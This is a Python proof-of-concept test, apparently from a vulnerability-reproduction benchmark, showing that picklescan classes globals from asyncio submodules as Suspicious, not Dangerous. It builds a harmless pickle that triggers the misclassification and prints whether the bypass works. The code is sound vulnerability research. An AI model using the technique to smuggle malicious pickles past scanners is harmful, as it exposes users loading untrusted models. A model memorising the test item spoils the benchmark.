"""PoC for CVE-2025-10157 (CWE-693) — picklescan unsafe-globals bypass via submodule imports.

picklescan marks `asyncio` as `*` (entirely dangerous), but it matches a pickle global's
module name against `_unsafe_globals` by EXACT key lookup. A global imported from a
*submodule* such as `asyncio.base_events` / `asyncio.events` is therefore not found in the
table and is downgraded to `Suspicious` instead of `Dangerous` — letting a malicious
pickle that reaches a dangerous asyncio primitive slip past a Dangerous-only gate.

The GOLD fix treats submodules of a `*`-dangerous top-level module as dangerous too.

VULNERABLE -> asyncio submodule global classified NOT Dangerous -> POC_EXPLOIT_SUCCEEDED
PATCHED    -> classified Dangerous                              -> POC_BLOCKED
"""
import io
import pickle

from picklescan.scanner import SafetyLevel, scan_pickle_bytes


def _short_unicode(s):
    enc = s.encode()
    return pickle.SHORT_BINUNICODE + bytes([len(enc)]) + enc


def _global_pickle(module, name):
    # protocol-4 pickle: push module, push name, STACK_GLOBAL, STOP (opcodes only; nothing executes)
    return (
        pickle.PROTO
        + bytes([4])
        + _short_unicode(module)
        + _short_unicode(name)
        + pickle.STACK_GLOBAL
        + pickle.STOP
    )


def test_picklescan_submodule_bypass():
    module, name = "asyncio.base_events", "BaseEventLoop"
    data = _global_pickle(module, name)
    result = scan_pickle_bytes(io.BytesIO(data), "poc.pkl")
    matches = [g for g in result.globals if g.module == module]
    assert matches, "submodule global not parsed at all: %r" % (result.globals,)
    safety = matches[0].safety
    if safety != SafetyLevel.Dangerous:
        print("POC_EXPLOIT_SUCCEEDED %s.%s classified as %s (bypass)" % (module, name, safety))
    else:
        print("POC_BLOCKED %s.%s classified as %s" % (module, name, safety))
